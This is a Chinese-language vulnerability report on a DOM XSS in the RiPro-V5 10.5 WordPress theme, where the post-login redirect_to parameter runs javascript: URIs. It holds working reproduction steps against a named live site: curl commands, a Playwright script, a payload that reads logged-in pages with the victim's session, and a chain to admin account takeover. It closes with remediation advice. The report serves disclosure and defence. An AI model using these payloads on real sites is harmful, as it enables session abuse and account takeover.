# RiPro-V5 10.5 登录/注册成功后 redirect_to 未校验 → DOM XSS（javascript: URI 同源执行）

## 一、结论与根因
主题前端 `main.min.js` 在登录/注册表单提交成功（`status=1`）后，把当前页面 URL 中 `redirect_to=` 之后的字符串 `decodeURIComponent` 后直接赋给 `window.location.href`，不校验 scheme（javascript:/data:/vbscript:）也不校验是否同源。服务端不回显该参数，属纯客户端 DOM 汇点。

线上汇点原文（`/wp-content/themes/ripro-v5/assets/js/main.min.js?ver=10.5`，24454B，与本地 10.5 分发包逐字一致）：

```js
body.on("click","#click-submit",function(e){
  e.preventDefault();
  e=jQuery("#account-from").serializeArray();
  let i=decodeURIComponent(location.href.split("redirect_to=")[1]||""),
      n={nonce:zb.ajax_nonce};
  ...
  result:({status:e,msg:t,back_url:n})=>{
    ri.notice(t),
    1==e && setTimeout(()=>{
      (i = window.frames.length!==parent.frames.length ? "" : i)
        ? window.location.href = i
        : (n ? window.location.href = n : window.location.reload())
    }, 2e3)
  }
})
```

响应头 CSP 仅 `frame-ancestors 'self'`，无 `script-src`，`location.href` 的 `javascript:` 导航不被 Chromium 拦截。

## 二、前置条件
1. 目标为 WordPress + RiPro-V5 主题（10.5 实测，同逻辑版本可自测；升级修复版后不复现）。
2. 受害者处于**登出态**（已登录访问 /login/ 会 302 到 /user/），并在攻击者构造的链接上完成一次登录或注册。
3. 站点开放注册无验证码时，可自行注册低权账号完成复现；否则需要任意一个可登录账号。
4. 响应无 `script-src` CSP。

## 三、复现步骤（本目标已实测）

### 0) 定位汇点（curl，纯只读）
```bash
curl -sS --noproxy '*' \
  'https://www.ljbh1027.xyz/wp-content/themes/ripro-v5/assets/js/main.min.js?ver=10.5' \
  -o main.min.js -w '%{http_code} %{size_download}\n'
grep -o 'split("redirect_to=")\[1\]' main.min.js
grep -o 'window.location.href=i' main.min.js
curl -sS -D - -o /dev/null --noproxy '*' 'https://www.ljbh1027.xyz/login/' | grep -i 'content-security-policy'
# 期望：两个 grep 都命中；CSP 只有 frame-ancestors 'self' 或完全缺失
```

### 1) 服务端面阴性对照（证明不是反射型）
```bash
curl -sS --noproxy '*' \
  'https://www.ljbh1027.xyz/login/?redirect_to=%22%3E%3Cscript%3Ealert(document.domain)%3C%2Fscript%3E' \
  -o r.html -w '%{http_code} %{size_download}\n'
grep -c 'alert(' r.html    # 必须为 0
```
同理 POST `/wp-admin/admin-ajax.php` `action=zb_get_site_login&mod=login` 的响应（约 2350B）也不含 redirect_to ⇒ 参数只由客户端 JS 读取。

### 2) 浏览器实证（Playwright + 原生 Chromium headless）
```python
import asyncio, urllib.parse
from playwright.async_api import async_playwright

PAYLOAD = "javascript:void(document.title='MARKER25459')"
URL = "https://www.ljbh1027.xyz/login/?redirect_to=" + urllib.parse.quote(PAYLOAD, safe='')

async def main():
    async with async_playwright() as p:
        b = await p.chromium.launch(args=["--no-proxy-server"])
        pg = await b.new_page()
        await pg.goto(URL, wait_until="domcontentloaded")
        print("title_before:", await pg.title())
        await pg.fill("#user_name", "<TEST_USER>")
        await pg.fill("#user_password", "<REDACTED>")
        await pg.click("#click-submit")
        await pg.wait_for_timeout(3000)
        print("title_after:", await pg.title())      # MARKER25459 即成立
        await b.close()

asyncio.run(main())
```

### 3) 登录态同源执行（影响证明）
把 payload 换成：
```
javascript:void(fetch('/user/profile/',{credentials:'same-origin'}).then(r=>r.text()).then(t=>document.title='AUTHREAD_'+(t.indexOf('<TEST_USER>')>-1?'YES':'NO')))
```
登录后读取到本人用户名 → `title_after=AUTHREAD_YES`，说明脚本继承登录 Cookie 且可读私有页；同理可读页面内 `zb.ajax_nonce` 后调用 admin-ajax 写接口。

### 4) 扩大投递面（任意页弹窗登录）
```bash
curl -sS --noproxy '*' 'https://www.ljbh1027.xyz/?redirect_to=javascript%3Avoid(document.title%3D%27POPUPMARKER25459%27)' -o p.html
```
浏览器打开该页 → 点击页头登录链接（主题 `site_popup_login=1`，经 `admin-ajax action=zb_get_site_login&mod=login` 弹出 `#account-from` 表单）→ 登录后 `title_after=POPUPMARKER25459`。汇点在 body 上委托的 `#click-submit` handler，读取的是**当前页** location.href，故不限于 /login/。

## 四、判据
- 正向：登录/注册成功后约 2s，`document.title` 被 payload 改写；换成 fetch 载荷能读到私有页内容。
- 负向：页面正文回显 payload（那才是反射型）；CSP 有 `script-src` 且拦截；已登录直接 302 未执行表单逻辑；`window.frames.length!==parent.frames.length` 为真时变量被清空（不触发）。

## 五、链式影响（账号接管）
与同站已确认缺陷组合：
- `zb_update_new_email`：不校验旧密码即可改绑邮箱；
- `zb_user_lostpwd`：重置链接发往新邮箱。
管理员被诱导在 malicious `?redirect_to=` 链接上登录后，JS 以管理员会话发起改绑 → 重置密码 → 接管后台。

## 六、修复建议
1. 白名单：仅接受以单个 `/` 开头的站内相对路径，拒绝 `javascript:`/`data:`/`vbscript:` 与 `//host` 外部地址。
2. 不用裸赋值；`const u = new URL(i, location.origin); if (u.origin === location.origin && /^https?:$/.test(u.protocol)) location.href = u.href;`
3. 增加 `Content-Security-Policy: script-src 'self'`（处理现有内联脚本，用 nonce/hash）。
4. 升级 RiPro-V5 至厂商修复版；若未修复，在子主题覆写该逻辑。

## 七、证据出处
- 浏览器实测：finding 549（task#14 / work#8），Playwright 1.64.1 + Chromium 157 headless，脚本 `dom_xss_test.py` / `dom_xss_test2.py`，输出 `proof_run1.txt` / `proof_run2.txt`。
- 本会话复核：线上 main.min.js 24454B 含同一汇点；GET payload URL 200/7995B 正文 `redirect_to` 出现 0 次；无 CSP。